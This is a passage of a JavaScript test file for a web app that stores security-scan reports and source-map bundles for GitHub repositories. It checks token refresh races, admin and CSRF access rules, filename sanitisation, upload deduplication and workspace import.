  assert.deepEqual([stored.accessToken, stored.refreshToken], ['new', 'r2'])
})

test('ensureUserAccessToken: a failed refresh returns a newer pair another instance stored, else null', async (t) => {
  const warning = t.mock.method(console, 'warn', () => {})
  const f = await tokenFixture(t), { now } = f
  const expired = { accessToken: 'old', refreshToken: 'r1', expiresAt: now - 1 }
  const theirs = { accessToken: 'theirs', refreshToken: 'r2', expiresAt: now + 28800 * 1000 }
  const refused = () => jsonResponse({ error: 'bad_refresh_token' })

  // Resolve a call, moving the mocked clock on while it waits: [token, ms waited].
  t.mock.timers.enable({ apis: ['setTimeout'] })
  const settle = async (fetchImpl) => {
    let done = false
    const call = f.token(fetchImpl).finally(() => { done = true })
    let waited = 0
    for (; waited < 5000; waited += 50) {
      await setImmediate()
      if (done) break
      t.mock.timers.tick(50)
    }
    return [await call, waited]
  }

  // Another instance spent r1 first and stored what GitHub gave it.
  await f.store(expired)
  const [first, firstWait] = await settle(async () => {
    await f.store(theirs)
    return refused()
  })
  assert.deepEqual([first, (await f.stored()).refreshToken], ['theirs', 'r2'])
  assert.ok(firstWait < 100, `waited ${firstWait}ms`)

  // GitHub refused this instance before the other one stored its pair.
  await f.store(expired)
  const [late, lateWait] = await settle(() => {
    setTimeout(() => { void f.store(theirs) }, 250)
    return refused()
  })
  assert.equal(late, 'theirs')
  assert.ok(lateWait >= 300 && lateWait < 400, `waited ${lateWait}ms`)
  assert.equal(warning.mock.callCount(), 0)

  // Nothing newer stored within a second → null.
  await f.store(expired)
  const [none, noneWait] = await settle(refused)
  assert.equal(none, null)
  assert.ok(noneWait >= 1000 && noneWait < 1100, `waited ${noneWait}ms`)

  // A different token stored, but expiring too → still null.
  const [stale] = await settle(async () => {
    await f.store({ accessToken: 'theirs-old', refreshToken: 'r9', expiresAt: now + 30_000 })
    return refused()
  })
  assert.equal(stale, null)

  // GitHub unreachable, or the request's fetch aborted: nothing says the token
  // was spent, so no wait.
  await f.store(expired)
  const [unreachable, unreachableWait] = await settle(() => Promise.reject(new Error('offline')))
  assert.equal(unreachable, null)
  assert.ok(unreachableWait < 100, `waited ${unreachableWait}ms`)
  assert.equal(warning.mock.callCount(), 3)
})

test('handleCallback: persists the user token for later repo listing', async t => {
  const db = openDb(t)
  const now = 1_700_000_000_000
  const fetchImpl = signInGithub({ token: { access_token: 'gho_user', refresh_token: 'ghr', expires_in: 28800 }, user: { id: 5, login: 'tok', name: null, avatar_url: null } })
  const user = await signedIn(db, await callback({ db, now, fetchImpl }), now)
  const tokens = await db.getUserTokens(user.id)
  assert.deepEqual([tokens.accessToken, tokens.refreshToken, tokens.expiresAt], ['gho_user', 'ghr', now + 28800 * 1000])
})

test('GET /api/admin/repositories: admin only; no stored token → tokenMissing', async t => {
  const db = openDb(t), path = '/api/admin/repositories', request = serverOf(db)
  const { alice, bob, cy } = await signInAs(db, { alice: 'admin', bob: 'manage', cy: 'none' })
  assert.equal((await request(path)).status, 401)
  assert.equal((await request(path, { session: cy })).status, 403)
  assert.equal((await request(path, { session: bob })).status, 403)
  // No slug + no token persisted for this user → the tokenMissing response.
  assert.deepEqual(await request(path, { session: alice }), { status: 200, body: { installUrl: null, repositories: [], tokenMissing: true } })
})

test('POST /api/admin/repositories/select: admin + CSRF; verifies access, persists, marks, deselects', async t => {
  const db = openDb(t), request = serverOf(db)
  // A non-expiring token so collectRepos can list the admin's public repos.
  const admin = await signIn(db, 'alice', { role: 'admin', tokens: userTokens })
  const none = await signIn(db, 'bob', { githubUserId: 2 })
  const select = async (repoId, selected, session = admin, csrf = undefined) => (await request('/api/admin/repositories/select', { session, csrf, body: { repoId, selected } })).status
  const github = t.mock.method(globalThis, 'fetch', () => assert.fail('no GitHub call needed')).mock

  // authz / CSRF / validation (no GitHub call reached)
  assert.equal(await select(1, true, none), 403)
  assert.equal(await select(1, true, admin, null), 403, 'CSRF missing')
  assert.equal(await select('x', true), 400, 'bad repoId')

  // Stub GitHub so collectRepos sees one reachable public repo (id 55).
  github.mockImplementation((url) => (String(url).includes('/user/repos')
    ? jsonResponse([listed(55, 'o/pub', { private: false, visibility: 'public', default_branch: 'main' })])
    : jsonResponse({}, 404)))
  assert.equal(await select(999, true), 404, 'not reachable')
  assert.equal(await select(55, true), 200)
  const stored = await db.listSelectedRepos()
  assert.deepEqual([stored.length, stored[0].fullName, stored[0].addedBy], [1, 'o/pub', admin.userId])
  // The listing now flags it selected; a public repo (no installation) is not
  // installed, so the default "Manage repositories" tab filters it out.
  const row = (await request('/api/admin/repositories', { session: admin })).body.repositories.find((r) => r.id === 55)
  assert.deepEqual([row.selected, row.installed], [true, false])

  // Deselect drops the row (no GitHub needed).
  github.mockImplementation(() => assert.fail('no GitHub call needed'))
  assert.equal(await select(55, false), 200)
  assert.deepEqual(await db.listSelectedRepos(), [])
})

test('db: reports — insert records metadata + attribution, list joins login, get reads, delete removes', async t => {
  const db = openDb(t)
  const now = Date.now()
  const uploadedBy = await db.upsertUser(identity(1, 'alice'), now)
  const { id } = reportRow(), { id: hiddenId } = reportRow()
  await db.insertReport(reportRow({ id, byteSize: 42, sha256: 'h4sh', uploadedBy }), now)
  const { visible: _, ...unpublished } = reportRow({ id: hiddenId, filename: 'hidden.json', byteSize: 3, sha256: 'hidden', uploadedBy })
  await db.insertReport(unpublished, now)

  const list = await db.listReports()
  assert.equal(list.length, 2)
  assert.equal(list.find((report) => report.id === hiddenId).visible, false)
  const listedReport = list.find((report) => report.id === id)
  assert.deepEqual(
    [listedReport.id, listedReport.filename, listedReport.byteSize, listedReport.sha256, listedReport.uploadedByLogin, listedReport.uploadedAt],
    [id, 'scan.json', 42, 'h4sh', 'alice', now],
  )

  const rec = await db.getReport(id)
  assert.deepEqual([rec.filename, rec.contentType, rec.uploadedBy], ['scan.json', 'application/json', uploadedBy])
  assert.equal(await db.getReport(randomUUID()), null) // unknown id → null

  assert.equal(await db.deleteReport(id), true)
  assert.equal(await db.deleteReport(id), false) // already gone → false
  assert.deepEqual((await db.listReports()).map((report) => report.id), [hiddenId])
  assert.equal(await db.deleteReport(hiddenId), true)
  assert.deepEqual(await db.listReports(), [])
})

test('db: uploader login is saved durably — the snapshot survives a removed uploader', async t => {
  const db = openDb(t)
  const now = Date.now()
  const uploadedBy = await db.upsertUser(identity(1, 'alice'), now)
  // Normal upload (uploader present) → the list shows the login.
  await db.insertReport(reportRow({ filename: 'r.json', sha256: 'x', uploadedBy, uploadedByLogin: 'alice' }), now)
  // A report whose uploader is already gone (uploaded_by NULL) keeps the durable
  // login snapshot — "who uploaded it" isn't lost.
  await db.insertReport(reportRow({ filename: 'g.json', sha256: 'y', uploadedByLogin: 'ghost' }), now)
  assert.deepEqual((await db.listReports()).map((r) => [r.filename, r.uploadedByLogin]), [['g.json', 'ghost'], ['r.json', 'alice']])
  // Bundles snapshot the uploader the same way.
  await db.insertBundle({ id: randomUUID(), integrity: 'sha512-A', filename: 'a.map', kind: 'sourcemap', byteSize: 1, uploadedBy: null, uploadedByLogin: 'ghost', repoId: null }, now)
  assert.equal((await db.listBundles())[0].uploadedByLogin, 'ghost')
})

test('GET /api/admin/reports: admin|manage only (401 unauth, 403 none, 200 admin|manage)', async t => {
  const db = openDb(t), path = '/api/admin/reports', request = serverOf(db)
  const { alice, bob, cy } = await signInAs(db, { alice: 'admin', bob: 'manage', cy: 'none' })
  assert.equal((await request(path)).status, 401)
  assert.equal((await request(path, { session: cy })).status, 403)
  assert.equal((await request(path, { session: bob })).status, 200)
  assert.deepEqual(await request(path, { session: alice }), { status: 200, body: { reports: [], maxBytes: config.maxReportBytes, repos: [], repoScopes: null } })
})

test('reports upload/download/delete: CSRF + role, sanitised filename, attribution, 413/400/404', async t => {
  // Small cap so the too-large path is cheap to exercise.
  const db = openDb(t), path = '/api/admin/reports', request = serverOf(db, { config: { ...config, maxReportBytes: 64 } })
  const { alice: session, bob } = await signInAs(db, { alice: 'admin', bob: 'none' })

  // authz / CSRF / validation (no bytes stored)
  assert.equal((await request(path, { session: bob, body: '{}' })).status, 403)
  assert.equal((await request(path, { session, csrf: null, body: '{}' })).status, 403, 'CSRF missing')
  assert.equal((await request(path, { session, body: '' })).status, 400)
  assert.equal((await request(path, { session, body: 'x'.repeat(100) })).status, 413, 'over the 64-byte cap')

  // Upload succeeds; the filename header is URL-decoded + path-stripped.
  const up = await request(path, { session, body: '{"findings":[]}',
    headers: { 'content-type': 'application/json', 'x-report-filename': encodeURIComponent(`sub/dir/scan${String.fromCodePoint(0x7f)}.json`) } })
  assert.equal(up.status, 201)
  const { id, slug } = up.body
  assert.match(id, UUID)
  assert.equal(slug, id.split('-').at(-1))

  // It lists with the sanitised filename + uploader attribution.
  const { reports } = (await request(path, { session })).body
  assert.equal(reports.length, 1)
  assert.deepEqual([reports[0].id, reports[0].filename, reports[0].uploadedByLogin], [id, 'sub_dir_scan.json', 'alice'])

  // Download returns the stored bytes + recorded content-type + a filename.
  const dl = await request(`${path}/${id}`, { session })
  assert.equal(dl.status, 200)
  assert.equal(dl.bytes.toString(), '{"findings":[]}')
  assert.equal(dl.headers['content-type'], 'application/json')
  assert.match(dl.headers['content-disposition'], /filename="sub_dir_scan\.json"/u)
  assert.equal(dl.headers['x-content-type-options'], 'nosniff') // uploader content-type can't be sniffed inline
  assert.equal((await request(`${path}/${randomUUID()}`, { session })).status, 404)

  // Delete needs CSRF; then the row is gone and a repeat 404s.
  assert.equal((await request(`${path}/${id}`, { session, csrf: null, method: 'DELETE' })).status, 403, 'CSRF missing')
  assert.equal((await request(`${path}/${id}`, { session, method: 'DELETE' })).status, 200)
  assert.deepEqual(await db.listReports(), [])
  assert.equal((await request(`${path}/${id}`, { session, method: 'DELETE' })).status, 404)
})

test('db: bundles — insert/get/list/delete, integrity dedup-key, report link + FK null on delete', async t => {
  const db = openDb(t)
  const now = Date.now()
  const uploadedBy = await db.upsertUser(identity(1, 'alice'), now)
  await db.selectRepo(connected, now)
  const bId = randomUUID()
  await db.insertBundle({ id: bId, integrity: 'sha512-AAA', filename: 'a.map', kind: 'sourcemap', byteSize: 10, uploadedBy, repoId: 7 }, now)

  assert.equal((await db.getBundleByIntegrity('sha512-AAA')).id, bId)
  assert.equal((await db.getBundle(bId)).filename, 'a.map')
  assert.equal(await db.getBundleByIntegrity('sha512-NOPE'), null)
  const [bl] = await db.listBundles()
  assert.deepEqual([bl.filename, bl.kind, bl.uploadedByLogin, bl.repoFullName], ['a.map', 'sourcemap', 'alice', 'o/r'])

  // A report that declared this integrity before the bundle landed → link it now.
  await db.insertReport(reportRow({ uploadedBy, bundleIntegrity: 'sha512-AAA' }), now)
  await db.linkReportsToBundle('sha512-AAA', bId)
  const [rl] = await db.listReports()
  assert.deepEqual([rl.bundleId, rl.bundleFilename, rl.bundleIntegrity], [bId, 'a.map', 'sha512-AAA'])

  // Deleting the bundle nulls the report's bundle_id (FK SET NULL) but keeps the
  // declared integrity, so a re-upload can re-link.
  assert.equal(await db.deleteBundle(bId), true)
  const [rl2] = await db.listReports()
  assert.deepEqual([rl2.bundleId, rl2.bundleFilename, rl2.bundleIntegrity], [null, null, 'sha512-AAA'])
  assert.equal(await db.deleteBundle(bId), false) // already gone
})

for (const [kind, suffix, body] of [
  ['report', '.generic-md', '{"source":"markdown-generic","findings":[]}'],
  ['bundle', '.map', '{"version":3,"sources":[],"mappings":""}'],
]) {
  test(`${kind} downloads preserve Unicode filenames in safe response headers`, async t => {
    const db = openDb(t), request = serverOf(db), session = await signIn(db, 'admin', { role: 'admin' })
    const filename = `审计: 产品 🚀 "draft" (100%) 'v1' *${suffix}`
    const path = `/api/admin/${kind}s`
    const created = await request(path, { session, body, headers: { [`x-${kind}-filename`]: encodeURIComponent(filename) } })
    assert.equal(created.status, 201)
    assert.equal(created.body.filename, filename, 'stored names remain readable')
    const downloaded = await request(`${path}/${created.body.id}`, { session })
    assert.equal(downloaded.status, 200)
    assert.equal((kind === 'bundle' ? brotliDecompressSync(downloaded.bytes) : downloaded.bytes).toString(), body)
    const header = downloaded.headers['content-disposition']
    assert.doesNotMatch(header, /[^\u0020-\u007E]/u, 'the entire header is ASCII')
    assert.match(header, /^attachment; filename="[^"\\]*"; filename\*=UTF-8''/u)
    const encoded = header.split("; filename*=UTF-8''")[1]
    assert.doesNotMatch(encoded, /['()*]/u, 'reserved extended-parameter characters are encoded')
    assert.equal(decodeURIComponent(encoded), filename)
  })
}

for (const [label, filename] of [
  ['short filename', 'export.csv'],
  ['long filename', `${'a'.repeat(250)}.csv`],
  ['encoded path and uppercase suffix', `reports/${'long name '.repeat(30)}.CSV`],
]) {
  test(`managed CSV reports support downloads, filtering, triage, and repository impact: ${label}`, async (t) => {
    const db = openDb(t), request = serverOf(db)
    const { admin, member } = await signInAs(db, { admin: 'admin', member: 'triage' })
    await db.selectRepo(connected, Date.now())
    const team = await addTeam(db, 'CSV team', 7, null, [member, seesSecurity])
    const read = async (url, session) => {
      const res = await request(url, { session })
      assert.equal(res.status, 200, url)
      return res.body
    }
    const created = await request('/api/admin/reports', { session: admin, body: managedCsv,
      headers: { 'x-report-filename': encodeURIComponent(filename), 'content-type': 'text/csv', ...at(7) } })
    assert.equal(created.status, 201)
    const rec = created.body
    assert.ok(rec.filename.length <= 200)
    assert.ok(rec.filename.endsWith(filename.endsWith('.CSV') ? '.CSV' : '.csv'), 'truncation must keep the format suffix')
    assert.equal(rec.analyzer, 'codex-security')
    assert.equal(rec.repoEmbedded, false)
    await db.setReportVisible(rec.id, true)
    const triage = `/api/reports/${rec.id}/triage?team=${team}`
    assert.equal(await read(`/api/admin/reports/${rec.id}`, admin), managedCsv)
    assert.equal(await read(`/api/reports/${rec.id}`, admin), managedCsv)
    const own = await read(`/api/teams/${team}/reports`, member)
    assert.deepEqual(readTeamResponse(own).reports[0].data.findings.map((finding) => finding.id), managedCsvIds)
    const annotate = async (session, id) => (await request(triage, { session, body: { entries: { [id]: { fix: 'Reviewed' } } } })).status
    assert.equal(await annotate(member, managedCsvIds[0]), 200)
    assert.equal(await annotate(member, managedCsvIds[1]), 200, 'external App findings survive dependency restrictions')
    assert.equal(await annotate(admin, managedCsvIds[1]), 200)
    assert.deepEqual(Object.keys((await read(triage, member)).entries).toSorted(), managedCsvIds.toSorted())
    assert.equal((await read('/api/admin/repositories/impact?repoId=7', admin)).triageCount, 2)
    await db.setTeamMember(team, member.userId, seesDependencies)
    assert.deepEqual((await read(`/api/teams/${team}/reports`, member)).reports[0].data.findings, [])
    assert.deepEqual((await read(triage, member)).entries, {})
    assert.equal(await annotate(member, managedCsvIds[0]), 404)
  })
}

for (const role of ['view', 'triage', 'admin']) {
  test(`report reads return 404 if metadata is deleted while bytes are loading (${role})`, async (t) => {
    const db = openDb(t), reportStore = fakeBlobStore(), request = serverOf(db, { reportStore })
    const session = await signIn(db, 'viewer', { role })
    await db.selectRepo(connected, Date.now())
    const team = await addTeam(db, 'Restricted CSV team', 7, null, [session, seesSecurity])
    const row = reportRow({ filename: 'export.csv', contentType: 'text/csv', byteSize: managedCsv.length, repoId: 7 })
    await db.insertReport(row, Date.now())
    await reportStore.put(row.id, Buffer.from(managedCsv))
    // Authorization succeeds first, but deletion wins before the pending blob
    // read returns. Keep those already-read bytes to reproduce the real race.
    t.mock.method(reportStore, 'get', async (reportId) => {
      const bytes = reportStore.map.get(reportId)
      assert.equal(await db.deleteReport(reportId), true)
      return bytes
    })
    // The answer whole: it never releases the forbidden dependency finding.
    assert.deepEqual(await request(role === 'admin' ? `/api/reports/${row.id}` : `/api/teams/${team}/reports`, { session }),
      { status: 404, body: { error: role === 'admin' ? 'no-report' : 'workspace-changed' } })
  })
}

test('report uploads reuse identical content, preserving stored metadata and triage', async t => {
  const { db, reportStore, alice, asAdmin } = await managerContentFixture(t)
  const bytes = JSON.stringify({ findings: [{ id: 'imported-finding', file: 'a.js' }] })
  const upload = (body, headers) => asAdmin('/api/admin/reports', { body, headers })
  const first = await upload(bytes, { 'x-report-filename': 'original.json', ...at(7, 'src') })
  assert.equal(first.status, 201)
  const { id } = first.body
  await db.setReportVisible(id, true)
  await db.setTriage('imported-finding', { color: 'red' }, alice.userId, 'alice', Date.now())
  const triage = await db.listTriage(['imported-finding'])
  const stored = await db.getReport(id)
  const count = reportStore.map.size
  for (const headers of [{}, { 'x-report-filename': 'renamed.json', ...at(8, 'elsewhere') }]) {
    assert.deepEqual(await upload(bytes, headers), { status: 200, body: {
      id, slug: stored.slug, filename: 'original.json', sha256: stored.sha256, byteSize: Buffer.byteLength(bytes),
      repoId: 7, repoDirectory: 'src', repoEmbedded: false, analyzer: null, visible: true, bundleId: null, deduped: true,
    } })
    assert.deepEqual(await db.getReport(id), stored)
    assert.equal(reportStore.map.size, count)
    assert.deepEqual(await db.listTriage(['imported-finding']), triage)
  }
  assert.equal((await upload(bytes.replace('a.js', 'b.js'))).status, 201, 'changed report content gets a new identity')
  assert.equal((await upload(managedCsv, { 'x-report-filename': 'raw.txt' })).status, 400)
  const csv = await upload(managedCsv, { 'x-report-filename': 'scan.csv' })
  assert.equal(csv.status, 201, 'a rejected upload must not prevent a valid CSV retry')
  assert.equal(csv.body.analyzer, 'codex-security')
  assert.equal((await upload(managedCsv, { 'x-report-filename': 'renamed.csv' })).status, 200)
})

// Holds what `store` is given, once written, until a second is written too.
function pairWrites(t, store) {
  const both = Promise.withResolvers(), put = store.put.bind(store)
  let writes = 0
  t.mock.method(store, 'put', async (...args) => {
    await put(...args)
    if (++writes === 2) both.resolve()
    await both.promise
  })
}

test('concurrent report uploads retain one row and blob, and discard a failed upload', async t => {
  const { db, reportStore, alice: session, request } = await managerContentFixture(t)
  pairWrites(t, reportStore)
  const other = serverOf(db, { reportStore })
  const body = JSON.stringify({ findings: [{ id: 'racing-finding' }] })
  const before = reportStore.map.size
  const replies = await Promise.all([request, other].map(server => server('/api/admin/reports', { session, body })))
  assert.deepEqual(replies.map(r => r.status).toSorted(), [200, 201])
  assert.equal(replies[0].body.id, replies[1].body.id)
  assert.equal(reportStore.map.size, before + 1)
  assert.equal((await db.listReports()).filter(r => r.sha256 === replies[0].body.sha256).length, 1)
  t.mock.method(db, 'insertOrReuseReport', () => { throw new Error('database unavailable') })
  assert.equal((await other('/api/admin/reports', { session, body: body + ' ' })).status, 500)
  assert.equal(reportStore.map.size, before + 1, 'failed insertion drops its orphan blob')
})

// A source map, and the api an import sends its requests by, as `session`.
const sourcemap = Buffer.from('{"version":3,"sources":["a.js"],"sourcesContent":["code"],"mappings":""}')
const sourcemapIntegrity = bundleIntegrity(sourcemap)
const importApi = (request, session) => async (path, body, headers) => {
  const answer = await request(path, { session, headers, body: body instanceof File ? Buffer.from(await body.arrayBuffer()) : body })
  assert.ok(answer.status < 300, answer.bytes.toString())
  return answer.body
}

test('reimporting a workspace reuses reports and bundles, including renamed copies, and keeps shared triage', async t => {
  const archiveStore = fakeBlobStore(), sourcemapStore = fakeBlobStore()
  const { db, reportStore, alice, request } = await managerContentFixture(t, { bundleStore: createBundleStore(archiveStore, sourcemapStore) })
  const content = JSON.stringify({ repo: { github: 'o/r', directory: 'src' }, bundleHashes: [sourcemapIntegrity], findings: [{ id: 'workspace-finding', file: 'a.js' }] })
  let loseReportReply = true
  const send = importApi(request, alice)
  const api = { async send(path, ...rest) {
    const answer = await send(path, ...rest)
    if (path === '/api/admin/reports' && loseReportReply) {
      loseReportReply = false
      throw new Error('lost upload response')
    }
    return answer
  } }
  const teams = []
  let first, firstBundle
  const before = reportStore.map.size
  for (let i = 0; i < 2; i++) {
    const plan = await prepareWorkspaceImport({ workspace: { name: `Import ${i}` },
      reports: [{ name: `report-${i}.json`, content }], triage: { 'workspace-finding': { color: 'red' } },
      bundles: [sourcemapIntegrity], bundleBlobs: [`source-${i}.map`, `renamed-${i}.map`].map(name => ({ name, integrity: sourcemapIntegrity, data: sourcemap.toString('base64') })),
    }, [{ repoId: 7, fullName: 'o/r' }])
    const options = { api, session: { id: alice.userId, role: 'admin', csrfToken: alice.csrfToken }, defaultRepo: i === 0 ? 7 : 8, includeTriage: true }
    if (i === 0) await assert.rejects(runWorkspaceImport(plan, options), /lost upload response/u)
    teams.push(await runWorkspaceImport(plan, options))
    first ??= plan.reports[0].uploaded.id
    firstBundle ??= plan.bundles[0].uploaded.id
    assert.equal(plan.reports[0].uploaded.id, first)
    assert.deepEqual(plan.bundles.map(bundle => bundle.uploaded.id), [firstBundle, firstBundle])
    assert.equal(plan.reports[0].uploaded.bundleId, firstBundle)
  }
  assert.equal(reportStore.map.size, before + 1)
  assert.equal((await db.listBundles()).length, 1)
  assert.equal(sourcemapStore.map.size, 1)
  assert.equal(archiveStore.map.size, 0)
  assert.equal((await db.getBundle(firstBundle)).filename, 'renamed-1.map', 'the latest upload names an uploaded bundle')
  assert.deepEqual((await db.listTriage(['workspace-finding'])).map(row => [row.findingId, row.color]), [['workspace-finding', 'red']])
  const catalog = await db.listTeamsForUser(alice.userId)
  for (const team of teams) {
    const imported = catalog.find(row => row.id === team.id)
    assert.equal(imported.reports.filter(r => r.id === first).length, 1)
    assert.deepEqual(imported.bundles.map(b => b.id), [firstBundle])
    assert.deepEqual((await db.listTeams()).find(row => row.id === team.id).repos.map(({ repoId }) => repoId), [7], 'bundle reuse grants its stored repository, not the new default')
  }
})

for (const withBundleBytes of [true, false]) {
  test(`workspace import reuses content from inactive repositories with ${withBundleBytes ? 'uploaded' : 'reference-only'} bundles`, async t => {
    const sourcemaps = fakeBlobStore()
    const { db, reportStore, alice, request } = await managerContentFixture(t, { bundleStore: createBundleStore(fakeBlobStore(), sourcemaps) })
    const content = JSON.stringify({ repo: { directory: 'new/path' }, bundleHashes: [sourcemapIntegrity], findings: [{ id: 'reassigned-finding', file: 'a.js' }] })
    const send = importApi(request, alice)
    const bundle = await send('/api/admin/bundles', sourcemap, { 'x-bundle-filename': 'source.map', ...at(7, 'old/path') })
    const report = await send('/api/admin/reports', content, { 'x-report-filename': 'report.json', ...at(7, 'old/path') })
    await db.setTriage('reassigned-finding', { color: 'red' }, alice.userId, 'alice', Date.now())
    const triage = await db.listTriage(['reassigned-finding'])
    const before = reportStore.map.size
    await db.deactivateRepo(7)
    const plan = await prepareWorkspaceImport({ workspace: { name: 'Import inactive content' }, reports: [{ name: 'renamed.json', content }],
      bundles: [sourcemapIntegrity], bundleBlobs: withBundleBytes ? [{ name: 'renamed.map', integrity: sourcemapIntegrity, data: sourcemap.toString('base64') }] : [],
    }, [{ repoId: 8, fullName: 'o/other' }])
    const team = await runWorkspaceImport(plan, { api: { send }, session: { id: alice.userId, role: 'admin', csrfToken: alice.csrfToken }, defaultRepo: 8, includeTriage: false })
    assert.equal(plan.reports[0].uploaded.id, report.id)
    const storedBundle = await db.getBundle(bundle.id), storedReport = await db.getReport(report.id)
    assert.deepEqual([storedReport.repoId, storedReport.repoDirectory, storedReport.visible, storedReport.bundleId], [8, 'new/path', true, bundle.id])
    assert.deepEqual([storedBundle.repoId, storedBundle.repoDirectory], [8, ''])
    assert.equal(reportStore.map.size, before)
    assert.equal((await db.listBundles()).length, 1)
    assert.equal(sourcemaps.map.size, 1)
    assert.deepEqual(await db.listTriage(['reassigned-finding']), triage)
    assert.equal((await db.listAllRepos()).find(row => row.repoId === 7).active, false, 'import does not reactivate the old repository')
    const imported = (await db.listTeamsForUser(alice.userId)).find(row => row.id === team.id)
    assert.equal(imported.reports.filter(row => row.id === report.id).length, 1)
    assert.deepEqual(imported.bundles.map(row => row.id), [bundle.id])
  })
}

test('concurrent bundle uploads keep only one record and stored blob', async t => {
  const { db, alice: session } = await managerContentFixture(t)
  const archives = fakeBlobStore(), sourcemaps = fakeBlobStore()
  const bundleStore = createBundleStore(archives, sourcemaps)
  pairWrites(t, bundleStore)
  const replies = await Promise.all([0, 1].map(i => serverOf(db, { bundleStore })('/api/admin/bundles',
    { session, body: '{"sources":[]}', headers: { 'x-bundle-filename': `source-${i}.map` } })))
  assert.deepEqual(replies.map(r => r.status).toSorted(), [200, 201])
  assert.equal(replies[0].body.id, replies[1].body.id)
  assert.equal((await db.listBundles()).length, 1)
  assert.equal(sourcemaps.map.size, 1)
  assert.equal(archives.map.size, 0)
})

test('bundles upload/download/delete: CSRF + role, sha512 dedup, kind, 413/400/404', async t => {
  const db = openDb(t), path = '/api/admin/bundles', request = serverOf(db, { config: { ...config, maxBundleBytes: 64 } })
  const { alice: session, bob } = await signInAs(db, { alice: 'admin', bob: 'none' })

  // authz / CSRF / validation
  assert.equal((await request(path, { session: bob, body: '{}' })).status, 403)
  assert.equal((await request(path, { session, csrf: null, body: '{}' })).status, 403, 'CSRF missing')
  assert.equal((await request(path, { session, body: '' })).status, 400)
  assert.equal((await request(path, { session, body: 'x'.repeat(100) })).status, 413, 'over the 64-byte cap')

  // Upload → 201 with the content-addressed integrity; '.map' → sourcemap kind.
  const body = '{"stasis":1}'
  const up = await request(path, { session, body, headers: { 'x-bundle-filename': 'app.js.map' } })
  assert.equal(up.status, 201)
  const { id, integrity } = up.body
  assert.match(id, UUID)
  assert.equal(integrity, bundleIntegrity(Buffer.from(body)))
  const { bundles } = (await request(path, { session })).body
  assert.deepEqual([bundles.length, bundles[0].kind, bundles[0].uploadedByLogin], [1, 'sourcemap', 'alice'])

  // Re-upload identical bytes → dedupe to the same row (no second copy).
  const dup = await request(path, { session, body, headers: { 'x-bundle-filename': 'copy.map' } })
  assert.deepEqual([dup.status, dup.body.id, dup.body.deduped], [200, id, true])
  assert.equal((await request(path, { session })).body.bundles.length, 1)

  // Download → octet-stream bytes; delete (CSRF) → gone; repeat → 404.
  const dl = await request(`${path}/${id}`, { session })
  assert.equal(dl.status, 200)
  assert.equal(dl.headers['content-encoding'], 'br')
  assert.equal(brotliDecompressSync(dl.bytes).toString(), body)
  assert.equal(dl.headers['content-type'], 'application/octet-stream')
  assert.equal(dl.headers['x-content-type-options'], 'nosniff')
  assert.equal((await request(`${path}/${id}`, { session, csrf: null, method: 'DELETE' })).status, 403, 'CSRF missing')
  assert.equal((await request(`${path}/${id}`, { session, method: 'DELETE' })).status, 200)
  assert.equal((await request(`${path}/${id}`, { session, method: 'DELETE' })).status, 404)
})

test('report↔bundle auto-link (both upload orders) + optional repo link', async t => {
  const db = openDb(t), request = serverOf(db), session = await signIn(db, 'alice', { role: 'admin' })
  await db.selectRepo({ ...repo, repoId: 42, fullName: 'o/repo' }, Date.now())
  const uploadBundle = (body, filename) => request('/api/admin/bundles', { session, body, headers: { 'x-bundle-filename': filename } })
  const uploadReport = (body, headers) => request('/api/admin/reports', { session, body: { findings: [], ...body }, headers })
  const listedReport = async id => (await request('/api/admin/reports', { session })).body.reports.find((r) => r.id === id)

  // ── Order A: bundle first, then a report that references it + links a repo ──
  const integA = bundleIntegrity(Buffer.from('{"a":1}'))
  const bundleA = (await uploadBundle('{"a":1}', 'a.map')).body
  const upR = await uploadReport({ bundleHashes: [integA] }, at(42))
  assert.deepEqual([upR.status, upR.body.bundleId, upR.body.repoId], [201, bundleA.id, 42])
  const rA = await listedReport(upR.body.id)
  assert.deepEqual([rA.bundleFilename, rA.repoFullName, rA.bundleIntegrity], ['a.map', 'o/repo', integA])

  // ── Order B: report first (bundle absent → unlinked), then the bundle ──
  const integB = bundleIntegrity(Buffer.from('{"b":2}'))
  const early = (await uploadReport({ bundleHashes: [integB] })).body
  assert.equal(early.bundleId, null) // not stored yet
  await uploadBundle('{"b":2}', 'b.map')
  const rB = await listedReport(early.id)
  assert.deepEqual([rB.bundleFilename, rB.bundleIntegrity], ['b.map', integB], 'auto-linked on bundle upload')

  // Unknown repo id on upload → 400 (validated against the selected set).
  assert.equal((await uploadReport({}, at(999999))).status, 400)
})

test('reports/bundles set-repo: db attach/detach + endpoint (role, CSRF, validation, 404)', async t => {
  const db = openDb(t), now = Date.now(), request = serverOf(db)
  const { alice, bob } = await signInAs(db, { alice: 'admin', bob: 'none' })
  await db.selectRepo(connected, now)
  const bundleId = randomUUID(), reportId = randomUUID()
  await db.insertReport(reportRow({ id: reportId }), now)
  await db.insertBundle({ id: bundleId, integrity: 'sha512-Z', filename: 'b.map', kind: 'sourcemap', byteSize: 3, uploadedBy: null, repoId: null }, now)
  const reportRepo = async () => (await db.listReports())[0].repoId

  // db layer: attach, detach, and not-found.
  assert.equal(await db.setReportRepo(reportId, 7), true)
  assert.equal(await reportRepo(), 7)
  assert.equal(await db.setReportRepo(reportId, null), true)
  assert.equal(await reportRepo(), null)
  assert.equal(await db.setReportRepo(randomUUID(), 7), false) // no such report
  assert.equal(await db.setBundleRepo(bundleId, 7), true)
  assert.equal((await db.listBundles())[0].repoId, 7)

  const setRepo = async (body, { session = alice, csrf } = {}) => (await request('/api/admin/reports/set-repo', { session, csrf, body })).status
  assert.equal(await setRepo({ reportId, repoId: 7 }, { session: bob }), 403)
  assert.equal(await setRepo({ reportId, repoId: 7 }, { csrf: null }), 403, 'CSRF missing')
  assert.equal(await setRepo({ reportId, repoId: 999 }), 400, 'repo not selected')
  assert.equal(await setRepo({ reportId: 'nope', repoId: 7 }), 404)
  assert.equal(await setRepo({ reportId, repoId: 7 }), 200)
  assert.equal(await reportRepo(), 7)
  assert.equal(await setRepo({ reportId, repoId: null }), 200)
  assert.equal(await reportRepo(), null)
  // bundle endpoint: the set-repo exact path is matched before the per-id prefix.
  assert.equal((await request('/api/admin/bundles/set-repo', { session: alice, body: { bundleId, repoId: 7 } })).status, 200)
})

test('db: teams — create/list/delete, repo (+path) & member (+perms) links, FK cascade', async t => {
  const db = openDb(t), now = Date.now()
  const uid = await db.upsertUser(identity(1, 'alice'), now)
  await db.selectRepo(connected, now)
  const tId = randomUUID()
  assert.equal(await db.createTeam(tId, 'Blue', now), true)
